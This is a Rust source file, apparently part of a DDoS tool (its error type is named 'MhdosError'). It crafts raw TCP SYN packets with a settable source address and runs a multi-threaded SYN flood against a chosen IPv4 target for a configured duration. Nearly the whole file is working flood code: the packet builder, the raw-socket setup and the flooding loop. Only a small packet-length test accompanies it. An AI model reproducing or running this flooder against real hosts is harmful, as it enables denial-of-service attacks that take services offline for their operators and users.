//! Linux raw IPv4 TCP SYN frames (`SOCK_RAW` + `IP_HDRINCL`). Requires `CAP_NET_RAW`.
//! Complexity: O(packets); checksums are O(header) per datagram.

#![cfg(all(feature = "raw-l4", target_os = "linux"))]

use crate::error::{MhdosError, Result};
use crate::stats::FloodStats;
use libc::{
    c_void, sendto, setsockopt, sockaddr_in, socket, AF_INET, IPPROTO_IP, IPPROTO_TCP, IP_HDRINCL,
    SOCK_RAW,
};
use std::mem;
use std::net::{Ipv4Addr, SocketAddr};
use std::os::fd::{AsRawFd, FromRawFd, OwnedFd};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::thread;
use std::time::{Duration, Instant};
use tokio::task::spawn_blocking;
use tracing::debug;

fn be16(n: u16) -> [u8; 2] {
    n.to_be_bytes()
}

fn be32(n: u32) -> [u8; 4] {
    n.to_be_bytes()
}

fn ip_checksum(buf: &[u8]) -> u16 {
    let mut sum: u32 = 0;
    let mut i = 0;
    while i + 1 < buf.len() {
        sum += u32::from(u16::from_be_bytes([buf[i], buf[i + 1]]));
        i += 2;
    }
    if i < buf.len() {
        sum += u32::from(buf[i]) << 8;
    }
    while sum >> 16 != 0 {
        sum = (sum & 0xffff) + (sum >> 16);
    }
    !(sum as u16)
}

fn tcp_checksum(src: Ipv4Addr, dst: Ipv4Addr, tcp: &[u8]) -> u16 {
    let mut sum: u32 = 0;
    for chunk in src.octets().chunks(2) {
        sum += u16::from_be_bytes([chunk[0], chunk[1]]) as u32;
    }
    for chunk in dst.octets().chunks(2) {
        sum += u16::from_be_bytes([chunk[0], chunk[1]]) as u32;
    }
    sum += 6u32 + tcp.len() as u32;
    let mut i = 0;
    while i + 1 < tcp.len() {
        sum += u32::from(u16::from_be_bytes([tcp[i], tcp[i + 1]]));
        i += 2;
    }
    if i < tcp.len() {
        sum += u32::from(tcp[i]) << 8;
    }
    while sum >> 16 != 0 {
        sum = (sum & 0xffff) + (sum >> 16);
    }
    !(sum as u16)
}

pub fn build_syn_packet(src: Ipv4Addr, dst: Ipv4Addr, sport: u16, dport: u16, seq: u32) -> Vec<u8> {
    let mut tcp = vec![0_u8; 20];
    tcp[0..2].copy_from_slice(&be16(sport));
    tcp[2..4].copy_from_slice(&be16(dport));
    tcp[4..8].copy_from_slice(&be32(seq));
    tcp[12] = 0x50;
    tcp[13] = 0x02;
    tcp[14..16].copy_from_slice(&be16(5840));
    let csum = tcp_checksum(src, dst, &tcp);
    tcp[16..18].copy_from_slice(&be16(csum));

    let total_len: u16 = 40;
    let mut ip = vec![0_u8; 20];
    ip[0] = 0x45;
    ip[2..4].copy_from_slice(&be16(total_len));
    ip[8] = 64;
    ip[9] = IPPROTO_TCP as u8;
    ip[12..16].copy_from_slice(&src.octets());
    ip[16..20].copy_from_slice(&dst.octets());
    let csum_ip = ip_checksum(&ip);
    ip[10..12].copy_from_slice(&be16(csum_ip));

    let mut pkt = Vec::with_capacity(40);
    pkt.extend_from_slice(&ip);
    pkt.extend_from_slice(&tcp);
    pkt
}

fn raw_socket_ipv4() -> std::io::Result<OwnedFd> {
    let fd = unsafe { socket(AF_INET, SOCK_RAW, IPPROTO_TCP) };
    if fd < 0 {
        return Err(std::io::Error::last_os_error());
    }
    let fd = unsafe { OwnedFd::from_raw_fd(fd) };
    let on: i32 = 1;
    let r = unsafe {
        setsockopt(
            fd.as_raw_fd(),
            IPPROTO_IP,
            IP_HDRINCL,
            &on as *const i32 as *const c_void,
            mem::size_of_val(&on) as libc::socklen_t,
        )
    };
    if r != 0 {
        return Err(std::io::Error::last_os_error());
    }
    Ok(fd)
}

#[derive(Debug, Clone)]
pub struct RawSynConfig {
    pub src_ipv4: Ipv4Addr,
    pub dst: SocketAddr,
    pub workers: usize,
    pub duration: Duration,
}

pub async fn run_raw_syn_flood(
    cfg: RawSynConfig,
    stats: Arc<FloodStats>,
    running: Arc<AtomicBool>,
) -> Result<()> {
    let SocketAddr::V4(dst) = cfg.dst else {
        return Err(MhdosError::BadProxyLine(
            "raw syn target must be IPv4 for this module".to_string(),
        ));
    };
    let dst_ip = *dst.ip();
    let dport = dst.port();
    let cfg = Arc::new(cfg);
    let mut handles = Vec::new();
    for _ in 0..cfg.workers.max(1) {
        let stats = stats.clone();
        let running = running.clone();
        let cfg = cfg.clone();
        handles.push(spawn_blocking(move || {
            let sock = match raw_socket_ipv4() {
                Ok(s) => s,
                Err(e) => {
                    debug!(error = %e, "raw socket");
                    stats.record_error();
                    return;
                }
            };
            let fd = sock.as_raw_fd();
            let deadline = Instant::now() + cfg.duration;
            while running.load(Ordering::Relaxed) && Instant::now() < deadline {
                let sport = fastrand::u16(32768..65535);
                let seq = fastrand::u32(..);
                let pkt = build_syn_packet(cfg.src_ipv4, dst_ip, sport, dport, seq);
                let sa = sockaddr_in {
                    sin_family: AF_INET as u16,
                    sin_port: u16::to_be(dport),
                    sin_addr: libc::in_addr {
                        s_addr: u32::from_be_bytes(dst_ip.octets()),
                    },
                    sin_zero: [0; 8],
                };
                let n = unsafe {
                    sendto(
                        fd,
                        pkt.as_ptr() as *const c_void,
                        pkt.len(),
                        0,
                        &sa as *const sockaddr_in as *const libc::sockaddr,
                        mem::size_of::<sockaddr_in>() as libc::socklen_t,
                    )
                };
                if n > 0 {
                    stats.record_send(n as u64);
                } else {
                    stats.record_error();
                }
                thread::sleep(Duration::from_millis(1));
            }
        }));
    }
    for h in handles {
        let _ = h.await;
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn syn_packet_len_and_nonzero_ip_checksum() {
        let p = build_syn_packet(
            Ipv4Addr::new(10, 0, 0, 1),
            Ipv4Addr::new(10, 0, 0, 2),
            12345,
            80,
            0xdeadbeef,
        );
        assert_eq!(p.len(), 40);
        assert_ne!(u16::from_be_bytes([p[10], p[11]]), 0);
    }
}
